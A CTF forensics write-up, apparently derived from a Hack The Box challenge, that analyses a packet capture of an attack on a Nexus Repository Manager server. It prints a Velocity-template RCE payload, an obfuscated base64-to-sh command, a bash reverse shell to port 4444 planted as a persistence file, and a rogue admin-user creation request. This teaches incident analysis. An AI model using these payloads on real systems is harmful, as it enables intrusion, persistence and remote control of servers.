# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C462E6C53FD26FE5`
> Repository: hackthebox/business-ctf-2025
> Original path: forensics/The Nexus Breach/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/forensics/The%20Nexus%20Breach/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

The Nexus Breach 4th February 2025 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Medium

## Concept

The Nexus Breach 4th February 2025 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Medium

## Objective

Decode the output of the command cat /sonatype-work/conf/security.xml, this file contains informations about all existing users and roles on the instance. Identify the admin user from this file: Answer: john_smith

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Familiarity with analyzing network traffic
- Analyzing and understanding logic behind Java/Bash obfuscated code
- Analyzing and detecting custom attacks

## Tools

python, strings, file, wireshark, tshark, john, pycryptodome

## Phases

### analysis: [1/10] Which credentials has been used to login on the platform? (e.g. username:password)

Apply the Wireshark filter http.response.code eq 200 && http.request.uri contains "/login" and inspect the HTTP request: Decode the Authorization header using BASE64 to reveal the credentials. Answer: admin:dL4zyVJ1y8UhT1hX1m

Documented artifact:
GET /nexus/service/local/authentication/login HTTP/1.1
Host: phoenix.htb:8081
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept-Encoding: gzip, deflate
Accept: application/json,application/vnd.siesta-error-v1+json,application/vnd.siesta-validation-errors-v1+json
Connection: keep-alive
X-Nexus-UI: true
X-Requested-With: XMLHttpRequest
Authorization: Basic YWRtaW46ZEw0enlWSjF5OFVoVDFoWDFt

**Expected:** reveal the credentials.

### analysis: [2/10] Which Nexus OSS version is in use? (e.g. 1.10.0-01)

Apply the Wireshark filter http.request.uri contains "/status". This endpoint is called via a GET request. The response contains an object with instance information, including the version: The same information can be retrieved from HTTP response header "Server": Nexus/2.15.1-02 Noelios-Restlet-Engine/1.1.6-SONATYPE-5348-V8 Answer: 2.15.1-02

**Expected:** {"data":{"appName":"Nexus Repository Manager","formattedAppName":"Nexus Repository Manager OSS 2.15.1-02","version":"2.15.1-02","apiVersion":"2.15.1-02","editionLong":"","editionShort":"OSS","attributionsURL":"http://links.sonatype.com/products/nexus/oss/attributions","purchaseURL":"http://links.sonatype.com/products/nexus/oss/store","userLicenseURL":"http://links.sonatype.com/products/nexus/oss/EULA","state":"STARTED","initializedAt":"2025-03-24 10:03:15.565 UTC","startedAt":"2025-03-24 10:03:16.359 UTC","lastConfigChange":"2025-03-24 10:03:16.359 UTC","firstStart":false,"instanceUpgraded":false,"configurationUpgraded":false,"baseUrl":"http://phoenix.htb:8081/nexus","licenseInstalled":false,"licenseExpired":false,"trialLicense":false}}

### exploitation: [3/10] The attacker created a new user for persistence. Which credentials has been set? (e.g. username:password)

Apply the Wireshark filter http.request.uri contains "/users". This endpoint is called via a POST request. The request contains an object with user information: Answer: adm1n1str4t0r:46vaGuj566

**Expected:** POST /nexus/service/local/users HTTP/1.1
Host: phoenix.htb:8081
User-Agent: python-requests/2.32.3
Accept-Encoding: gzip, deflate
Accept: application/json
Connection: keep-alive
Content-Type: application/json; charset=UTF-8
Authorization: Basic YWRtaW46ZEw0enlWSjF5OFVoVDFoWDFt
Cookie: NXSESSIONID=8e38dcb7-7f98-4c5d-bba0-cd74abbc6f76
Content-Length: 192

{"data": {"userId": "adm1n1str4t0r", "firstName": "Persistent", "lastName": "Admin", "email": "adm1n1str4t0r@phoenix.htb", "status": "active", "roles": ["nx-admin"], "password": "46vaGuj566"}}

### analysis: [5/10] The tampered library contains encrypted communication logic. What is the secret key used for session encryption? (e.g. Secret123)

Analysis of the decompiled code reveals obfuscated AES encryption. The key undergoes a custom transformation before use, so the used value for encryption is not directly in plain text. To obtain the effectively used value it's possible to use this code (obtained after stripping and modifying the original source code): Answer: vuvtuYXvHYvW"#vu

```java
import java.nio.charset.StandardCharsets;
import java.util.Base64;

public class App {
    private static final String pKzLq7 = Base64.getEncoder().encodeToString(xYzWq8("3t9834".getBytes(), 55));
    private static final String wYrNb2 = Base64.getEncoder().encodeToString(xYzWq8("s3cr".getBytes(), 77));
    private static final String xVmRq1 = Base64.getEncoder().encodeToString(xYzWq8("354r".getBytes(), 23));
    private static final String aDsZx9 = Base64.getEncoder().encodeToString(xYzWq8("34".getBytes(), 42));

    private static final int[] nQoMf6 = {3, 2, 1, 0};

    public static void main(String[] args) {
        try {
            String jAbTs3 = mNoPq5();
            System.out.println("Generated Key: " + jAbTs3);
        } catch (Exception zXlMp2) {
            zXlMp2.printStackTrace();
        }
    }

    private static String mNoPq5() throws Exception {
        String[] cWlNz5 = {
            fGhJk6(pKzLq7, 55),
            fGhJk6(wYrNb2, 77),
            fGhJk6(xVmRq1, 23),
            fGhJk6(aDsZx9, 42)
        };

        StringBuilder qTxMv7 = new StringBuilder();
        for (int dZrWp4 : nQoMf6) {
            qTxMv7.append(cWlNz5[dZrWp4]);
        }
        return gDF5a(qTxMv7.toString());
    }

    private static String fGhJk6(String gZrMx9, int tPyWl3) {
        byte[] jKtXp5 = Base64.getDecoder().decode(gZrMx9);
        byte[] yNrQz4 = xYzWq8(jKtXp5, tPyWl3);
        return new String(yNrQz4, StandardCharsets.UTF_8);
    }

    private static byte[] xYzWq8(byte[] mBxNz8, int qVyWp1) {
        byte[] rTzXk6 = new byte[mBxNz8.length];
        for (int vJlNy3 = 0; vJlNy3 < mBxNz8.length; vJlNy3++) {
            rTzXk6[vJlNy3] = (byte) (mBxNz8[vJlNy3] ^ qVyWp1);
        }
        return rTzXk6;
    }

    private static String gDF5a(String bHJ2k) {
        StringBuilder fPL7m = new StringBuilder();
        int zQW3x = 7;
        for (char c : bHJ2k.toCharArray()) {
            int yTR8v = ((c ^ zQW3x) + 33) % 94 + 33;
            fPL7m.append((char) yTR8v);
        }
        return fPL7m.toString();
    }
}
```

**Expected:** reveals obfuscated AES encryption.

### exploitation: [6/10] Which is the name of the function that manages the (AES) string decryption process? (e.g. aVf41)

The DECRYPT_MODE flag indicates the function responsible for AES decryption. Answer: uJtXq5

```java
private static String uJtXq5(String kVzNy4, String pWlXq7) throws Exception {
    SecretKeySpec bFyMp6 = new SecretKeySpec(pWlXq7.getBytes(StandardCharsets.UTF_8), "AES");
    Cipher tZrXq9 = Cipher.getInstance("AES");
    tZrXq9.init(Cipher.DECRYPT_MODE, bFyMp6);
    return new String(tZrXq9.doFinal(Base64.getDecoder().decode(kVzNy4)));
}
```

### exploitation: [7/10] Which is the system command that triggered the reverse shell execution for this session running the tampered JAR? (e.g. "java .... &")

Apply the Wireshark filter http.request.uri contains "xml" and inspect the HTTP request: This payload can be reconducted to CVE-2024-5082 (RCE vulnerability) and the command used to run the tampered JAR that triggers the reverse shell is visible as parameter of exec function. Answer: java -jar /sonatype-work/storage/snapshots/com/phoenix/toolkit/1.0/PhoenixCyberToolkit-1.0.jar &

Documented artifact:
PUT /nexus/service/local/repositories/releases/content/com/artsploit/nexus-rce/maven-metadata.xml HTTP/1.1
Host: phoenix.htb:8081
User-Agent: python-requests/2.32.3
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: text/xml
Authorization: Basic YWRtaW46ZEw0enlWSjF5OFVoVDFoWDFt
Cookie: NXSESSIONID=8e38dcb7-7f98-4c5d-bba0-cd74abbc6f76
Content-Length: 563

#set($engine="")
#set($run=$engine.getClass().forName("java.lang.Runtime"))
#set($runtime=$run.getRuntime())
#set($proc=$runtime.exec("java -jar /sonatype-work/storage/snapshots/com/phoenix/toolkit/1.0/PhoenixCyberToolkit-1.0.jar &"))
#set($null=$proc.waitFor())
#set($istr=$proc.getInputStream())
#set($chr=$engine.getClass().forName("java.lang.Character"))
#set($output="")
#set($string=$engine.getClass().forName("java.lang.String"))
#foreach($i in [1..$istr.available()])
#set($output=$output.concat($string.valueOf($chr.toChars($istr.read()))))
#end
$output

### exploitation: [8/10] Which is the first executed command in the encrypted reverse shell session? (e.g. whoami)

Getting the answer for this question requires decryption of the encrypted session traffic related to port 4444 using previous found informations. Script to decode input and outputs of system executed commands: The encrypted.txt file should contain all base64 strings extracted from the network capture of the entire stream that can be obtained using filter tcp.stream eq 1 on Wireshark and following it. Taking first decoded result of the string gives the answer. Answer: uname -a

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64

key = b'vuvtuYXvHYvW"#vu'
input_file = 'encrypted.txt'

def decrypt_line_ecb(line):
    line = line.strip()
    if not line:
        return None

    try:
        encrypted_data = base64.b64decode(line)
    except Exception as e:
        print(f"Base64 error: {e}")
        return None

    try:
        cipher = AES.new(key, AES.MODE_ECB)
        decrypted = cipher.decrypt(encrypted_data)
        # Unpad if necessary
        try:
            decrypted = unpad(decrypted, AES.block_size)
        except:
            pass

        return decrypted.decode('utf-8', errors='ignore')
    except Exception as e:
        print(f"Decryption error: {e}")
        return None

def main():
    print("Decrypting lines using AES/ECB...\n")
    with open(input_file, 'r') as f:
        for idx, line in enumerate(f.readlines(), 1):
            line = line.strip()
            if line:
              print(f"Line {idx}:")
              result = decrypt_line_ecb(line)
              if result:
                  print(f"Decrypted:\n{result}\n")
              else:
                  print("Could not decrypt.\n")

if __name__ == "__main__":
    main()
```

**Expected:** outputs of system executed commands: The encrypted.

### analysis: [9/10] Which other legit user has admin permissions on the Nexus instance (excluding "adm1n1str4t0r" and "admin")? (e.g. john_doe)

Decode the output of the command cat /sonatype-work/conf/security.xml, this file contains informations about all existing users and roles on the instance. Identify the admin user from this file: Answer: john_smith

Documented artifact:

  2.0.5
  
    
      deployment
      Deployment
      User
      b2a0e378437817cebdf753d7dff3dd75483af9e0
      active
      deployment@corp.htb
    
    
      anonymous
      Nexus
      Anonymous User
      $shiro1$SHA-512$1024$zVANUnbAR2sp7I00pquLIQ==$5u2+o6DUtQ46YOOnk3PVCEobyqNaq2It6Rpf/jq0Se3EtObgr+mTUOOfEPBzyfSeLJgQCdkCbWnJvE1sNLbQ0A==
      active
      anonymous@corp.htb
    
    
      john_smith
      john
      smith
      $shiro1$SHA-512$1024$rWbh6j+8PZjTJwmq5L1RbA==$NoNDVWu1XN90QAnLGaOQ7nMVa0kOH28mnRb+U4cKwaJzox1isD+zSsKR5oSgEtqJzHpO/ZNDLEdOTnNCrdwsSw==
      active
      john_smith@corp.htb
    
    
      brad_smith
      Brad
      Smith
      $shiro1$SHA-512$1024$KxTwUY

**Expected:** output of the command cat /sonatype-work/conf/security.

### exploitation: [10/10] The attacker wrote something in a specific file to maintain persistence, which is the full path? (e.g. /path/file)

Using the decoding script and taking the last executed command in the session gives: Applying a base64 decoding operation returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.phoenix-updater

```bash
echo "Z0g0PSJFZCI7a00wPSJ4U3oiO2M9ImNoIjtMPSI0IjtyUVc9IiI7ZkUxPSJsUSI7cz0iICc9b2djbFJYWWtCWGR0Z1hhdVYyYm9Cbkx2VTJaaEozYjBOM0xySjNiMzFTWndsSGRoNTJiejlDSTR0Q0lrOVdib05HSW1ZQ0l5VkdkaFJHYzExQ2VwNVdadmhHY3U4U1puRm1jdlIzY3ZzbWN2ZFhMbEJYZTBGbWJ2TjNMZzRESWlFakorQURJMFFETjA4eU15NENNeDRDTXg0Q014OENjalIzTDJWR1p2QWlKK0FTYXRBQ2F6Rm1ZaUF5Ym9OV1oKJyB8IHIiO0h4Sj0icyI7SGMyPSIiO2Y9ImFzIjtrY0U9InBhcyI7Y0VmPSJhZSI7ZD0ibyI7Vjl6PSI2IjtQOGM9ImlmIjtVPSIgLWQiO0pjPSJlZiI7TjBxPSIiO3Y9ImIiO3c9ImUiO2I9InYgfCI7VHg9IkVkcyI7eFpwPSIiCng9JChldmFsICIkSGMyJHckYyRyUVckZCRzJHckYiRIYzIkdiR4WnAkZiR3JFY5eiRyUVckTCRVJHhacCIpCmV2YWwgIiROMHEkeCRIYzIkclFXIgo=" | base64 --decode | sh
```

**Expected:** returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.

### exploitation: [10/10] The attacker wrote something in a specific file to maintain persistence, which is the full path? (e.g. /path/file) (command 2)

Using the decoding script and taking the last executed command in the session gives: Applying a base64 decoding operation returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.phoenix-updater

```bash
gH4="Ed";kM0="xSz";c="ch";L="4";rQW="";fE1="lQ";s=" '=ogclRXYkBXdtgXauV2boBnLvU2ZhJ3b0N3LrJ3b31SZwlHdh52bz9CI4tCIk9WboNGImYCIyVGdhRGc11Cep5WZvhGcu8SZnFmcvR3cvsmcvdXLlBXe0FmbvN3Lg4DIiEjJ+ADI0QDN08yMy4CMx4CMx4CMx8CcjR3L2VGZvAiJ+ASatACazFmYiAyboNWZ
' | r";HxJ="s";Hc2="";f="as";kcE="pas";cEf="ae";d="o";V9z="6";P8c="if";U=" -d";Jc="ef";N0q="";v="b";w="e";b="v |";Tx="Eds";xZp=""
x=$(eval "$Hc2$w$c$rQW$d$s$w$b$Hc2$v$xZp$f$w$V9z$rQW$L$U$xZp")
eval "$N0q$x$Hc2$rQW"
```

**Expected:** returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.

### exploitation: [10/10] The attacker wrote something in a specific file to maintain persistence, which is the full path? (e.g. /path/file) (command 3)

Using the decoding script and taking the last executed command in the session gives: Applying a base64 decoding operation returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.phoenix-updater

```bash
echo "bash -i >& /dev/tcp/{target_ip}/4444 0>&1" > /sonatype-work/storage/.phoenix-updater && chmod +x /sonatype-work/storage/.phoenix-updater
```

**Expected:** returns: Modifying "eval" to "echo" and executing it returns: Answer: /sonatype-work/storage/.

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `forensics/The Nexus Breach/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/forensics/The%20Nexus%20Breach/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
